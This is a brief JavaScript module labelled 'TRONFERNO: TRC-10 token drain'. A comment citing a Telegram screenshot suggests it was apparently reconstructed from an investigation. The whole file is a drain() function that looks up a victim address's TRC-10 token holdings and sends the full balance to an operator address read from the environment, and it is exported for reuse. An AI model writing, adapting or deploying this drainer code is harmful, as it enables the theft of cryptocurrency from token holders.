/**
 * TRONFERNO: TRC-10 token drain
 * CONFIRMED — Telegram screenshot #4.
 */
const OPERATOR_ADDRESS = process.env.TRON_OPERATOR_ADDRESS;

async function drain(tronWeb, victimAddress, tokenId) {
  const account = await tronWeb.trx.getAccount(victimAddress);
  const assets = account.assetV2 || [];

  const token = assets.find(a => a.key === String(tokenId));
  if (!token || token.value === 0) return null;

  const tx = await tronWeb.trx.sendToken(
    OPERATOR_ADDRESS,
    token.value,
    String(tokenId),
    victimAddress
  );

  return { tx_id: tx.txid, amount: token.value, token_id: tokenId };
}

module.exports = { drain };
